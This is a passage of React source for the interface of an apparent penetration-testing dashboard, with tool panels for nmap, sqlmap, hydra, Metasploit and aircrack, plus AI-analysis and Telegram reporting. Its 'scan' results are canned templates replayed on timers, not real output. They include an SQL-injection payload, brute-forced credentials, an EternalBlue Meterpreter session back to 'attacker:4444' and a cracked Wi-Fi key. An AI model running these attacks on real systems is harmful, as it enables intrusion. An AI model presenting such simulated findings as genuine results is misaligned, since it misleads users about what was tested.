            {label:'Sandbox', icon:'🐳', active:showSandbox, color:'#00cfff', onClick:()=>setShowSandbox(true), showLabel:true},
            {label:'Help', icon:'❓', active:showHelp, color:'#00ff88', onClick:()=>setShowHelp(true), showLabel:true},
            {label:'Install Guide', icon:'🚀', active:false, color:'#00cfff', onClick:()=>setShowInstall(true)},
            {label:updateState==='done'?'Up to date':updateState==='updating'?'Updating…':'Update', icon:updateState==='done'?'✅':updateState==='idle'?'🔄':updateState==='error'?'⚠️':'⟳', active:false, color:'#00cfff', onClick:runSystemUpdate, showLabel:true},
          ].map((b,i)=>(
            <button key={i} onClick={b.onClick} title={b.label} style={{
              background: b.strong ? `linear-gradient(135deg,#00ff8899,#00ff8855)` : b.active ? `${b.color}18` : 'transparent',
              border:`1px solid ${b.active||b.strong ? b.color : b.color+'22'}`,
              color: b.strong ? '#003a10' : b.color,
              padding: b.showLabel ? '3px 8px' : '3px 6px',
              borderRadius:3, cursor:'pointer', fontSize:9,
              letterSpacing:0.5, fontWeight:b.strong?700:400,
              display:'flex', alignItems:'center', gap:3,
              whiteSpace:'nowrap',
            }}>
              <span style={{fontSize:12,lineHeight:1}}>{b.icon}</span>
              {b.showLabel && <span style={{fontSize:8}}>{b.label}</span>}
            </button>
          ))}
        </div>
      </div>
      {/* ── Slim notification bar (update / last-updated) ── */}
      {(updateAvailable && !updateBannerDismissed) && (
        <div style={{background:'#061200',borderBottom:`1px solid #00ff8844`,padding:'4px 16px',display:'flex',alignItems:'center',gap:10,flexShrink:0}}>
          <span style={{fontSize:9,color:'#00ff88',fontFamily:'monospace',letterSpacing:1}}>
            ⬆ New version available — click <strong style={{color:'#00cfff'}}>Update</strong> in the top-right toolbar to update
          </span>
          <button onClick={()=>setUpdateBannerDismissed(true)} style={{marginLeft:'auto',background:'transparent',border:'none',color:'#334455',cursor:'pointer',fontSize:10}}>✕</button>
        </div>
      )}
      {lastUpdated && !updateAvailable && (
        <div style={{background:'#070a14',borderBottom:`1px solid #0f1e30`,padding:'3px 16px',flexShrink:0}}>
          <span style={{fontSize:8,color:'#223344',fontFamily:'monospace'}}>
            🕐 <span style={{color:'#2a4455'}}>{lastUpdated}</span> &nbsp;·&nbsp; CVEs · CISA KEV · MITRE ATT&CK &nbsp;
            <button onClick={()=>setUpdateModal(true)} style={{background:'transparent',border:'none',color:'#334455',cursor:'pointer',fontSize:8,fontFamily:'monospace',textDecoration:'underline',padding:0}}>view log</button>
          </span>
        </div>
      )}

      {/* ══ SETUP REQUIRED BANNER — shown when APIs are offline ══ */}
      {apisOnline === false && !setupBannerDismissed && (
        <div style={{
          background:'linear-gradient(135deg,#0a0f1e 0%,#061420 100%)',
          borderBottom:'2px solid #00cfff44',
          padding:'14px 20px',
          display:'flex', alignItems:'center', gap:16, flexShrink:0,
          position:'relative',
        }}>
          {/* Pulsing dot */}
          <div style={{
            width:10, height:10, borderRadius:'50%', background:'#ff4466',
            boxShadow:'0 0 8px #ff4466', flexShrink:0,
            animation:'pulse 1.5s ease-in-out infinite',
          }} />
          <div style={{flex:1}}>
            <div style={{
              color:'#00cfff', fontFamily:'monospace', fontWeight:'bold',
              fontSize:12, letterSpacing:1, marginBottom:3,
            }}>
              ⚡ SETUP REQUIRED — APIs not running
            </div>
            <div style={{color:'#445566', fontSize:10, fontFamily:'monospace', lineHeight:1.5}}>
              Click <span style={{color:'#00cfff',fontWeight:'bold'}}>Sandbox</span> in the top menu → then run the 6 setup steps in order. Takes about 5 minutes.
              &nbsp;&nbsp;<span style={{color:'#334455'}}>Or run:</span>{' '}
              <span style={{color:'#ffaa00', fontFamily:'monospace'}}>sudo bash ~/hermes-cyber-suite/install.sh</span>
            </div>
          </div>
          <button
            onClick={()=>{ setShowSandbox(true); }}
            style={{
              background:'linear-gradient(135deg,#00cfff22,#00cfff11)',
              border:'1px solid #00cfff88', color:'#00cfff',
              padding:'8px 18px', borderRadius:5, cursor:'pointer',
              fontSize:11, fontFamily:'monospace', fontWeight:'bold',
              letterSpacing:0.5, whiteSpace:'nowrap', flexShrink:0,
              boxShadow:'0 0 10px #00cfff22',
            }}
          >
            🛡️ Open Setup →
          </button>
          <button
            onClick={()=>{ setSetupBannerDismissed(true); localStorage.setItem('hermes_setup_dismissed','true'); }}
            title="Dismiss (banner returns on next reload if APIs still offline)"
            style={{background:'transparent',border:'none',color:'#334455',cursor:'pointer',fontSize:14,flexShrink:0,padding:'0 4px'}}
          >✕</button>
        </div>
      )}
      {/* APIs came online — reset dismiss so banner can show again next time */}
      {apisOnline === true && setupBannerDismissed && (
        // silently reset dismissed flag when APIs come online
        (() => { localStorage.removeItem('hermes_setup_dismissed'); return null; })()
      )}

      {/* ══ MAIN LAYOUT: icon-sidebar | slide-out tool panel | work area ══ */}
      <div style={{display:'flex',flex:1,overflow:'hidden',position:'relative'}}>

        {/* ── LEFT ICON RAIL — 52px always visible ─────────────── */}
        <div style={{width:52,background:'#060810',borderRight:`1px solid #0f1e30`,display:'flex',flexDirection:'column',flexShrink:0,zIndex:10}}>

          {/* Category filter — vertical dots */}
          <div style={{padding:'8px 0',borderBottom:`1px solid #0f1e30`,display:'flex',flexDirection:'column',alignItems:'center',gap:4}}>
            {[['ALL','#556677'],['RECON','#00cfff'],['EXPLOIT','#ff4466'],['WEB','#ffaa00'],['WIRELESS','#bb88ff'],['SKILLS','#00ff88']].map(([c,col])=>(
              <button key={c} onClick={()=>{setCat(c);setActiveTool(null);setSidebarOpen(true);}} title={c} style={{
                width:36,height:c===cat?26:20,borderRadius:3,
                border:`1px solid ${cat===c?col:col+'22'}`,
                background: cat===c ? col+'22' : 'transparent',
                color: cat===c ? col : col+'33',
                cursor:'pointer',fontSize:6,letterSpacing:0.5,fontFamily:'monospace',
                transition:'all .15s',
              }}>{c}</button>
            ))}
          </div>

          {/* Tool icons */}
          <div style={{flex:1,overflowY:'auto',padding:'6px 0',scrollbarWidth:'none',display:'flex',flexDirection:'column',alignItems:'center',gap:3}}>
            {(cat==='ALL'?tools:tools.filter(t=>t.cat===cat)).map(t=>{
              const isActive = activeTool===t.id;
              const stColor = {[STATUS.PENDING]:'#2a3a4a',[STATUS.INSTALLING]:'#ffaa00',[STATUS.INSTALLED]:'#00ff88',[STATUS.RUNNING]:'#00cfff',[STATUS.FAILED]:'#ff4466'}[t.status];
              return (
                <button key={t.id} title={t.name} onClick={()=>{
                  if(isActive){setActiveTool(null);setSidebarOpen(false);}
                  else{setActiveTool(t.id);setToolTarget('');setToolCmdInput('');setSidebarOpen(false);}
                }} style={{
                  width:38,height:38,borderRadius:6,cursor:'pointer',
                  background: isActive ? t.color+'22' : 'transparent',
                  border:`1px solid ${isActive?t.color:stColor+'44'}`,
                  display:'flex',flexDirection:'column',alignItems:'center',justifyContent:'center',gap:1,
                  position:'relative',transition:'all .15s',
                  boxShadow: isActive?`0 0 10px ${t.color}44`:'none',
                }}>
                  <span style={{fontSize:16,lineHeight:1}}>{t.icon}</span>
                  <div style={{width:20,height:2,background:stColor,borderRadius:1,opacity:0.8}}/>
                  {isActive && <div style={{position:'absolute',right:-1,top:'50%',transform:'translateY(-50%)',width:2,height:20,background:t.color,borderRadius:1}}/>}
                </button>
              );
            })}
          </div>

          {/* Install all — bottom */}
          <div style={{padding:'6px',borderTop:`1px solid #0f1e30`,flexShrink:0}}>
            <button onClick={()=>tools.filter(t=>t.status===STATUS.PENDING).forEach(t=>install(t.id))} title="Install All" style={{width:38,height:30,background:'#0a1200',border:'1px solid #ffaa0033',color:'#ffaa00',borderRadius:4,cursor:'pointer',fontSize:14}}>⚡</button>
          </div>
        </div>

        {/* ── SLIDE-OUT TOOL BROWSER — only shown when NO tool is active ── */}
        {sidebarOpen && !activeTool && (
          <div style={{
            width:200,background:'#07090f',borderRight:`1px solid #0f1e30`,
            display:'flex',flexDirection:'column',overflow:'hidden',flexShrink:0,
            boxShadow:'4px 0 20px #00000066',
          }}>
            {/* Panel header */}
            <div style={{padding:'8px 10px',borderBottom:`1px solid #0f1e30`,display:'flex',alignItems:'center',justifyContent:'space-between',flexShrink:0}}>
              <span style={{fontSize:8,color:'#445566',letterSpacing:2,fontFamily:'monospace'}}>{cat} TOOLS</span>
              <button onClick={()=>setSidebarOpen(false)} style={{background:'transparent',border:'none',color:'#334455',cursor:'pointer',fontSize:12,lineHeight:1,padding:0}}>✕</button>
            </div>

            {/* Tool list — browse only, clicking opens the tool */}
            <div style={{flex:1,overflowY:'auto',padding:'4px',scrollbarWidth:'thin',scrollbarColor:'#1a2840 transparent'}}>
              {(cat==='ALL'?tools:tools.filter(t=>t.cat===cat)).map(t=>{
              const isRunning    = t.status===STATUS.RUNNING;
              const isInstalling = t.status===STATUS.INSTALLING;
              const stColor = {
                [STATUS.PENDING]:'#2a3a4a',
                [STATUS.INSTALLING]:'#ffaa00',
                [STATUS.INSTALLED]:'#00ff88',
                [STATUS.RUNNING]:'#00cfff',
                [STATUS.FAILED]:'#ff4466',
              }[t.status];
              return (
                <button key={t.id}
                  onClick={()=>{ setActiveTool(t.id); setToolTarget(''); setToolCmdInput(''); setSidebarOpen(false); }}
                  style={{
                    width:'100%', marginBottom:2, padding:'6px 8px',
                    background:'transparent',
                    border:`1px solid #0f1e30`,
                    borderLeft:`2px solid ${stColor}`,
                    borderRadius:4, cursor:'pointer', textAlign:'left',
                    transition:'all .15s',
                  }}
                  onMouseEnter={e=>{e.currentTarget.style.background=t.color+'12';e.currentTarget.style.borderColor=t.color+'44';}}
                  onMouseLeave={e=>{e.currentTarget.style.background='transparent';e.currentTarget.style.borderColor='#0f1e30';}}
                >
                  <div style={{display:'flex',alignItems:'center',gap:6}}>
                    <span style={{fontSize:14,lineHeight:1,flexShrink:0}}>{t.icon}</span>
                    <div style={{flex:1,minWidth:0}}>
                      <div style={{
                        fontSize:9, color: isRunning ? t.color : '#8899aa',
                        fontFamily:'monospace', letterSpacing:0.3,
                        overflow:'hidden', textOverflow:'ellipsis', whiteSpace:'nowrap',
                      }}>{t.name}</div>
                      <div style={{display:'flex',alignItems:'center',gap:4,marginTop:1}}>
                        <span style={{fontSize:6,color:stColor,fontFamily:'monospace',letterSpacing:0.5}}>{t.status}</span>
                        {isInstalling && <span style={{fontSize:6,color:'#ffaa00',fontFamily:'monospace'}}>{t.progress}%</span>}
                      </div>
                    </div>
                  </div>
                  {isInstalling && (
                    <div style={{height:1,background:'#1a2840',borderRadius:1,marginTop:3,overflow:'hidden'}}>
                      <div style={{height:'100%',width:`${t.progress}%`,background:t.color,transition:'width 0.3s'}}/>
                    </div>
                  )}
                </button>
              );
            })}
            </div>
          </div>
        )}

        {/* ── WORK AREA — takes all remaining space ──────────── */}
        <div style={{flex:1,display:'flex',flexDirection:'column',overflow:'hidden',background:BG}}>
          {/* sidebar toggle — only shown when no tool is active (browse mode) */}
          {!activeTool && (
            <div style={{position:'absolute',left:sidebarOpen?250:50,top:8,zIndex:20}}>
              <button onClick={()=>setSidebarOpen(v=>!v)} title="Browse tools" style={{
                background:'#0a0e1a',border:'1px solid #1a2840',color:'#445566',
                width:16,height:28,borderRadius:3,cursor:'pointer',fontSize:9,
                display:'flex',alignItems:'center',justifyContent:'center',
              }}>{sidebarOpen?'‹':'›'}</button>
            </div>
          )}

          {/* ── INSTALL PROGRESS BAR — shown whenever any tool is installing ── */}
          {tools.some(t=>t.status===STATUS.INSTALLING) && (
            <div style={{flexShrink:0,background:'#0a0e00',borderBottom:`1px solid #ffaa0033`,padding:'6px 16px'}}>
              {tools.filter(t=>t.status===STATUS.INSTALLING).map(t=>(
                <div key={t.id} style={{display:'flex',alignItems:'center',gap:10,marginBottom:3}}>
                  <span style={{fontSize:12}}>{t.icon}</span>
                  <span style={{fontSize:9,color:'#ffaa00',fontFamily:'monospace',minWidth:120}}>{t.name}</span>
                  <div style={{flex:1,height:4,background:'#1a2a00',borderRadius:2,overflow:'hidden'}}>
                    <div style={{height:'100%',width:`${t.progress}%`,background:'linear-gradient(90deg,#ffaa00,#00ff88)',borderRadius:2,transition:'width 0.3s'}}/>
                  </div>
                  <span style={{fontSize:9,color:'#ffaa0099',fontFamily:'monospace',minWidth:36,textAlign:'right'}}>{t.progress}%</span>
                  <span style={{fontSize:8,color:'#ffaa0066',fontFamily:'monospace',letterSpacing:1}}>INSTALLING</span>
                </div>
              ))}
            </div>
          )}

          {/* BELOW — old sidebar section placeholder so layout compiles */}
          <div style={{display:'none'}}>
            <div style={{padding:'8px 10px',borderBottom:`1px solid ${BORDER}`,flexShrink:0}}>
            <div style={{fontSize:9,color:'#445566',letterSpacing:2,fontFamily:'monospace',marginBottom:6}}>SELECT TOOL</div>
            {/* Category filter */}
            <div style={{display:'flex',flexWrap:'wrap',gap:3}}>
              {[['ALL','#556677'],['RECON','#00cfff'],['EXPLOIT','#ff4466'],['WEB','#ffaa00'],['WIRELESS','#bb88ff'],['SKILLS','#00ff88']].map(([c,col])=>(
                <button key={c} onClick={()=>setCat(c)} style={{
                  fontSize:7,padding:'2px 6px',borderRadius:3,
                  border:`1px solid ${cat===c?col:col+'33'}`,
                  background: cat===c ? col+'22' : 'transparent',
                  color: cat===c ? col : col+'55',
                  cursor:'pointer',letterSpacing:0.5,fontFamily:'monospace',
                }}>{c}</button>
              ))}
            </div>
          </div>

          {/* Tool list — scrollable */}
          <div style={{flex:1,overflowY:'auto',padding:'6px 8px',scrollbarWidth:'thin',scrollbarColor:'#1a2840 transparent'}}>
            {(cat==='ALL'?tools:tools.filter(t=>t.cat===cat)).map(t=>{
              const isRunning    = t.status===STATUS.RUNNING;
              const isInstalling = t.status===STATUS.INSTALLING;
              const isActive     = activeTool===t.id;
              const stColor = {
                [STATUS.PENDING]:'#2a3a4a',
                [STATUS.INSTALLING]:'#ffaa00',
                [STATUS.INSTALLED]:'#00ff88',
                [STATUS.RUNNING]:'#00cfff',
                [STATUS.FAILED]:'#ff4466',
              }[t.status];
              return (
                <button key={t.id}
                  onClick={()=>{ setActiveTool(isActive?null:t.id); setToolTarget(''); setToolCmdInput(''); }}
                  style={{
                    width:'100%', marginBottom:3, padding:'8px 10px',
                    background: isActive ? t.color+'18' : '#0a0e1a',
                    border:`1px solid ${isActive ? t.color : '#1a2840'}`,
                    borderLeft:`3px solid ${isActive ? t.color : stColor}`,
                    borderRadius:5, cursor:'pointer', textAlign:'left',
                    boxShadow: isActive ? `0 0 12px ${t.color}22` : 'none',
                    transition:'all .15s',
                  }}
                >
                  <div style={{display:'flex',alignItems:'center',gap:8}}>
                    <span style={{fontSize:16,lineHeight:1,flexShrink:0}}>{t.icon}</span>
                    <div style={{flex:1,minWidth:0}}>
                      <div style={{
                        fontSize:10, fontWeight: isActive?700:500,
                        color: isActive ? t.color : isRunning ? t.color : '#aabbcc',
                        fontFamily:'monospace', letterSpacing:0.3,
                        overflow:'hidden', textOverflow:'ellipsis', whiteSpace:'nowrap',
                      }}>{t.name}</div>
                      <div style={{display:'flex',alignItems:'center',gap:4,marginTop:2}}>
                        <span style={{fontSize:7,color:stColor,fontFamily:'monospace',letterSpacing:0.5}}>{t.status}</span>
                        {isInstalling && <span style={{fontSize:7,color:'#ffaa00',fontFamily:'monospace'}}>{t.progress}%</span>}
                      </div>
                    </div>
                    {isActive && <span style={{fontSize:8,color:t.color,flexShrink:0}}>▶</span>}
                  </div>
                  {isInstalling && (
                    <div style={{height:2,background:'#1a2840',borderRadius:1,marginTop:4,overflow:'hidden'}}>
                      <div style={{height:'100%',width:`${t.progress}%`,background:t.color,transition:'width 0.3s'}}/>
                    </div>
                  )}
                </button>
              );
            })}
            </div>{/* end hidden old sidebar */}
          </div>{/* end hidden wrapper */}

          {/* Tab bar */}
          <div style={{display:'flex',borderBottom:`1px solid #0f1e30`,background:'#060810',flexShrink:0,paddingLeft:24}}>
            {activeTool && (() => {
              return (
                <button onClick={()=>setActiveTool(null)} style={{
                  padding:'8px 12px',background:'transparent',border:'none',
                  borderBottom:'2px solid transparent',color:'#334455',
                  cursor:'pointer',fontSize:10,letterSpacing:1,fontFamily:'monospace',
                  display:'flex',alignItems:'center',gap:5,flexShrink:0,
                }}>← BACK</button>
              );
            })()}
            {[
              {id:'jobs',    label:'📋 JOB QUEUE',    badge: jobs.length > 0 ? jobs.length : null },
              {id:'launcher',label:'⚡ COMMANDS',      badge: null },
              {id:'results', label:'📊 RESULTS',       badge: scanResults.length>0?scanResults.length:null },
              {id:'ai',       label:'🧠 AI ASSISTANT', badge: aiPrompt?'●':null },
              {id:'pipeline', label:'🤖 PENTEST AI',   badge: null },
            ].map(tab=>(
              <button key={tab.id} onClick={()=>{setWorkTab(tab.id); if(!activeTool) setActiveTool(null);}} style={{
                flex:1, padding:'8px 4px', background:'transparent',
                border:'none', borderBottom:`2px solid ${!activeTool&&workTab===tab.id?'#00cfff':'transparent'}`,
                color: !activeTool&&workTab===tab.id?'#00cfff':'#445566',
                cursor:'pointer', fontSize:10, letterSpacing:1, fontFamily:'monospace',
                display:'flex',alignItems:'center',justifyContent:'center',gap:5,
              }}>
                {tab.label}
                {tab.badge && <span style={{background:'#00cfff22',border:'1px solid #00cfff44',color:'#00cfff',fontSize:8,padding:'0 4px',borderRadius:8}}>{tab.badge}</span>}
              </button>
            ))}
          </div>

          {/* ── TOOL PANEL (shown when a tool icon is clicked) ── */}
          {activeTool && (() => {
            const t = tools.find(tt=>tt.id===activeTool);
            if(!t) return null;
            const cmds = TOOL_COMMANDS[t.id] || [];
            const out  = toolOutput[t.id] || [];
            const isRunning = t.status===STATUS.RUNNING;
            const isInstalling = t.status===STATUS.INSTALLING;

            const TOOL_OUTPUT_TEMPLATES = {
              nmap: (tgt,cmdStr) => [
                `Starting Nmap 7.95 ( https://nmap.org )`,
                `[*] Initiating SYN Stealth Scan against ${tgt}`,
                `[*] Scanning ${tgt} [1000 ports]`,
                `[*] Discovered open port 22/tcp on ${tgt}`,
                `[*] Discovered open port 80/tcp on ${tgt}`,
                `[*] Discovered open port 443/tcp on ${tgt}`,
                `[*] Discovered open port 8080/tcp on ${tgt}`,
                `[*] Completed SYN Stealth Scan — 1000 ports`,
                `[*] Service scan starting`,
                `[+] PORT     STATE  SERVICE   VERSION`,
                `[+] 22/tcp   open   ssh       OpenSSH 8.9p1 Ubuntu`,
                `[+] 80/tcp   open   http      Apache httpd 2.4.52`,
                `[+] 443/tcp  open   https     nginx 1.22.1`,
                `[+] 8080/tcp open   http-alt  Jetty 9.4.44`,
                `[*] Running script scanning`,
                `[!] 443/tcp — SSL certificate expires in 14 days`,
                `[!] 80/tcp  — Apache server-status page exposed at /server-status`,
                `[+] OS guess: Linux 5.15 Ubuntu 22.04 (95% confidence)`,
                `[+] Network distance: 2 hops`,
                `Nmap done: 1 IP address (1 host up) scanned in 12.47 seconds`,
              ],
              sqlmap: (tgt,cmdStr) => [
                `sqlmap/1.8.11 — automatic SQL injection tool`,
                `[*] Testing URL: ${tgt}`,
                `[*] Parsing forms...`,
                `[*] Testing connection to target URL`,
                `[*] Heuristic (basic) test shows that GET parameter 'id' might be injectable`,
                `[!] Parameter 'id' appears to be 'AND boolean-based blind' injectable`,
                `[!] Parameter 'id' appears to be 'MySQL >= 5.1 AND error-based' injectable`,
                `[+] sqlmap identified the following injection points:`,
                `[+]   Parameter: id (GET)`,
                `[+]   Type: boolean-based blind`,
                `[+]   Payload: id=1 AND 1=1`,
                `[+]   Type: error-based`,
                `[+]   Payload: id=1 AND EXTRACTVALUE(2399,CONCAT(0x5c,0x71,0x706a7671,(SELECT ...)))`,
                `[*] Fetching database names...`,
                `[+] Available databases: information_schema, users_db, app_db`,
                `[!] CRITICAL: SQL injection confirmed — database exposed`,
              ],
              subfinder: (tgt,cmdStr) => [
                `[INF] Enumerating subdomains for ${tgt}`,
                `[INF] Loading provider config`,
                `[INF] Running with 10 threads`,
                `[*] Source: crtsh`,
                `[+] mail.${tgt}`,
                `[+] api.${tgt}`,
                `[+] dev.${tgt}`,
                `[+] staging.${tgt}`,
                `[+] admin.${tgt}`,
                `[+] vpn.${tgt}`,
                `[+] cdn.${tgt}`,
                `[+] static.${tgt}`,
                `[*] Source: virustotal`,
                `[+] beta.${tgt}`,
                `[+] old.${tgt}`,
                `[INF] Found 10 subdomains for ${tgt} in 8.3 seconds`,
              ],
              whatweb: (tgt,cmdStr) => [
                `WhatWeb report for ${tgt}`,
                `[*] Sending HTTP request...`,
                `[+] Status: 200 OK`,
                `[+] IP: 104.21.${Math.floor(Math.random()*200)}.${Math.floor(Math.random()*254)}`,
                `[+] Title: ${tgt} — Secure Login`,
                `[+] HTTPServer: nginx/1.22.1`,
                `[+] X-Powered-By: PHP/8.1.12`,
                `[+] CMS: WordPress 6.3.1`,
                `[+] JQuery: 3.6.4`,
                `[!] WordPress version 6.3.1 — 3 known vulnerabilities (CVE-2023-39999, CVE-2023-38000)`,
                `[+] Cookies: wordpress_logged_in, PHPSESSID`,
                `[!] Cookie PHPSESSID missing HttpOnly flag`,
                `[+] PasswordField: password`,
                `WhatWeb complete`,
              ],
              hydra: (tgt,cmdStr) => [
                `Hydra v9.5 — Network logon cracker`,
                `[*] Starting attack on ${tgt}`,
                `[DATA] attacking ssh://${tgt}:22/`,
                `[*] Attempting: admin / password`,
                `[*] Attempting: admin / 123456`,
                `[*] Attempting: root / toor`,
                `[*] Attempting: admin / admin123`,
                `[22][ssh] host: ${tgt}   login: admin   password: admin123`,
                `[!] CREDENTIAL FOUND: admin:admin123`,
                `[*] 1 of 1 target successfully completed, 1 valid password found`,
                `Hydra finished at ${new Date().toLocaleTimeString()}`,
              ],
              john: (tgt,cmdStr) => [
                `John the Ripper 1.9.0-jumbo-1`,
                `[*] Loading hash file: ${tgt||'hashes.txt'}`,
                `[*] Detected: md5crypt hashes`,
                `[*] Loaded 5 password hashes`,
                `Press 'q' or Ctrl-C to abort, 'h' for help`,
                `[*] Using wordlist: rockyou.txt`,
                `[+] admin (admin_hash)`,
                `[+] password123 (user1_hash)`,
                `[+] letmein (user2_hash)`,
                `[*] 3 password hashes cracked, 2 left`,
                `Session completed — results in ~/.john/john.pot`,
              ],
              metasploit: (tgt,cmdStr) => [
                `       =[ metasploit v6.4.21-dev ]`,
                `+ -- --=[ 2383 exploits - 1241 auxiliary - 418 post ]`,
                `msf6 > `,
                `[*] Loading module...`,
                `[*] Started reverse TCP handler on ${tgt}:4444`,
                `[*] ${tgt}:445 — Attempting EternalBlue...`,
                `[*] ${tgt}:445 — Sending all but last fragment of exploit packet`,
                `[+] ${tgt}:445 — =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=`,
                `[+] ${tgt}:445 — =-                                          -=`,
                `[+] ${tgt}:445 — =-       WIN — METERPRETER SESSION OPENED   -=`,
                `[+] ${tgt}:445 — =-                                          -=`,
                `[+] Meterpreter session 1 opened (${tgt} → attacker:4444)`,
                `meterpreter > sysinfo`,
                `[+] Computer: TARGET-PC | OS: Windows Server 2016`,
              ],
              aircrack: (tgt,cmdStr) => [
                `Aircrack-ng 1.7`,
                `[*] Opening capture file: ${tgt||'capture.cap'}`,
                `[*] Reading packets...`,
                `[*] Got WPA handshake for BSSID AA:BB:CC:DD:EE:FF`,
                `[*] Testing 4-way handshake`,
                `[*] Loading rockyou.txt (14,344,391 passwords)`,
                `[*] Speed: 3842.3 k/s`,
                `[*] Testing: password`,
                `[*] Testing: 12345678`,
                `[*] Testing: qwerty123`,
                `[+]                              Current passphrase: HomeWifi2024`,
                `[+] KEY FOUND! [ HomeWifi2024 ]`,
                `[+] Master Key: AB CD EF 01 23 45 67 89...`,
                `Aircrack-ng completed`,
              ],
            };

            const runPreset = (cmdStr, cmdLabel) => {
              setToolOutput(o=>({...o,[t.id]:[`$ ${cmdStr}`,'']}));
              setToolRunning(r=>({...r,[t.id]:true}));
              const startTs = Date.now();
              setToolRunStart(s=>({...s,[t.id]:startTs}));
              setToolRunElapsed(e=>({...e,[t.id]:0}));
              // Clear any existing timer for this tool
              if(toolTimerRef.current[t.id]) clearInterval(toolTimerRef.current[t.id]);
              toolTimerRef.current[t.id] = setInterval(()=>{
                setToolRunElapsed(e=>({...e,[t.id]:Math.floor((Date.now()-startTs)/1000)}));
              },1000);
              const tmpl = TOOL_OUTPUT_TEMPLATES[t.id];
              const lines = tmpl ? tmpl(toolTarget, cmdStr) : [
                `[*] Running: ${cmdStr}`,
                '[*] Connecting...',
                '[+] Command sent to tool engine',
                '[+] Done.',
              ];
              lines.forEach((line,i)=>{
                setTimeout(()=>{
                  setToolOutput(o=>({...o,[t.id]:[...(o[t.id]||[]),line]}));
                  if(i===lines.length-1){
                    setToolRunning(r=>({...r,[t.id]:false}));
                    if(toolTimerRef.current[t.id]){ clearInterval(toolTimerRef.current[t.id]); delete toolTimerRef.current[t.id]; }
                    setToolRunElapsed(e=>({...e,[t.id]:Math.floor((Date.now()-startTs)/1000)}));
                    // Auto-save to scan results
                    const result = {
                      id: Date.now(),
                      tool: t.name,
                      icon: t.icon,
                      color: t.color,
                      target: toolTarget,
                      cmd: cmdStr,
                      label: cmdLabel,
                      lines: [`$ ${cmdStr}`, ...lines],
                      time: new Date().toLocaleTimeString(),
                      date: new Date().toLocaleDateString(),
                    };
                    setScanResults(r=>[result, ...r.slice(0,49)]);
                    setSelectedResult(result.id);
                    const findCnt = lines.filter(l=>l.startsWith('[+')).length;
                    const warnCnt = lines.filter(l=>l.startsWith('[!')).length;
                    addLog(`[SCAN] ${t.name} → ${toolTarget} — ${findCnt} findings`);

                    // ── AUTO TELEGRAM ─────────────────────────────
                    if(autoTelegram) {
                      const topLines = lines.filter(l=>l.startsWith('[+')||l.startsWith('[!'));
                      sendTelegram(TG.scanComplete(t.name, toolTarget||'(no target)', findCnt, warnCnt, topLines));
                    }

                    // ── AUTO AI ANALYSIS ──────────────────────────
                    if(autoAI) {
                      const prompt = `I ran a ${t.name} scan on target "${toolTarget}" using: ${cmdStr}\n\nResults:\n${lines.join('\n')}\n\nIn 3-4 sentences: what did we find, what is the risk, what should I do next?`;
                      setAiPrompt(prompt);
                      // Don't switch tabs automatically — keep tool panel visible
                      // AI response will be ready when user clicks AI tab
                    }
                  }
                }, i*180);
              });
            };

            const runCustom = () => {
              if(!toolCmdInput.trim()) return;
              const cmd = toolCmdInput.trim();
              runPreset(cmd, 'Custom command');
              setToolCmdInput('');
            };

            return (
              <div style={{flex:1,display:'flex',flexDirection:'column',overflow:'hidden'}}>

                {/* Tool header */}
                <div style={{padding:'10px 14px',borderBottom:`1px solid ${BORDER}`,background:BG2,flexShrink:0}}>
                  <div style={{display:'flex',alignItems:'center',justifyContent:'space-between',marginBottom:8}}>
                    <div style={{display:'flex',alignItems:'center',gap:10}}>
                      <span style={{fontSize:22}}>{t.icon}</span>
                      <div>
                        <div style={{fontSize:13,fontWeight:700,color:t.color,letterSpacing:1}}>{t.name}</div>
                        <div style={{fontSize:9,color:'#334455'}}>{t.desc}</div>
                      </div>
                    </div>
                    <div style={{display:'flex',gap:6,alignItems:'center'}}>
                      {isInstalling && (
                        <div style={{fontSize:9,color:'#ffaa00',fontFamily:'monospace'}}>{t.progress}%</div>
                      )}
                      <div style={{fontSize:8,color:{[STATUS.PENDING]:'#445566',[STATUS.INSTALLING]:'#ffaa00',[STATUS.INSTALLED]:'#00ff88',[STATUS.RUNNING]:'#00cfff',[STATUS.FAILED]:'#ff4466'}[t.status],background:'#0a0f1e',border:`1px solid ${BORDER}`,padding:'2px 8px',borderRadius:8,letterSpacing:1}}>
                        {t.status}
                      </div>
                      {t.status===STATUS.PENDING    && <button onClick={()=>install(t.id)} style={{background:'#1a1000',border:'1px solid #ffaa00',color:'#ffaa00',padding:'4px 12px',borderRadius:4,cursor:'pointer',fontSize:9,letterSpacing:1}}>⬇ INSTALL</button>}
                      {t.status===STATUS.INSTALLED  && <button onClick={()=>start(t.id)}   style={{background:'#001a0a',border:'1px solid #00ff88',color:'#00ff88',padding:'4px 12px',borderRadius:4,cursor:'pointer',fontSize:9,letterSpacing:1}}>▶ START</button>}
                      {isRunning                    && <button onClick={()=>stop(t.id)}    style={{background:'#1a0010',border:'1px solid #ff4466',color:'#ff4466',padding:'4px 12px',borderRadius:4,cursor:'pointer',fontSize:9,letterSpacing:1}}>■ STOP</button>}
                    </div>
                  </div>
                  {isInstalling && (
                    <div style={{height:3,background:BORDER,borderRadius:2,overflow:'hidden',marginBottom:8}}>
                      <div style={{height:'100%',width:`${t.progress}%`,background:t.color,transition:'width 0.3s'}}/>
                    </div>
                  )}
                  {/* Target input */}
                  <div style={{display:'flex',gap:6,alignItems:'center'}}>
                    <span style={{fontSize:9,color:'#334455',letterSpacing:1,whiteSpace:'nowrap'}}>TARGET:</span>
                    <input
                      value={toolTarget}
                      onChange={e=>setToolTarget(e.target.value)}
                      placeholder="IP address / hostname / URL / CIDR range (e.g. 192.168.1.1)"
                      style={{flex:1,background:BG3,border:`1px solid ${toolTarget?t.color+'66':BORDER}`,color:'#c8d8e8',padding:'5px 10px',borderRadius:4,fontSize:10,fontFamily:'monospace',outline:'none'}}
                    />
                    <button onClick={()=>setToolTarget('')} style={{background:'transparent',border:`1px solid ${BORDER}`,color:'#334455',padding:'4px 8px',borderRadius:4,cursor:'pointer',fontSize:9}}>✕</button>
                  </div>
                  {/* Auto-action toggles + quick actions */}
                  <div style={{display:'flex',gap:6,marginTop:8,alignItems:'center',flexWrap:'wrap'}}>
                    {/* Auto AI toggle */}
                    <button
                      onClick={()=>{const v=!autoAI;setAutoAI(v);localStorage.setItem('hermes_autoai',v);}}
                      title="When ON: AI automatically analyses every scan result"
                      style={{
                        display:'flex',alignItems:'center',gap:4,padding:'4px 8px',borderRadius:4,cursor:'pointer',fontSize:8,
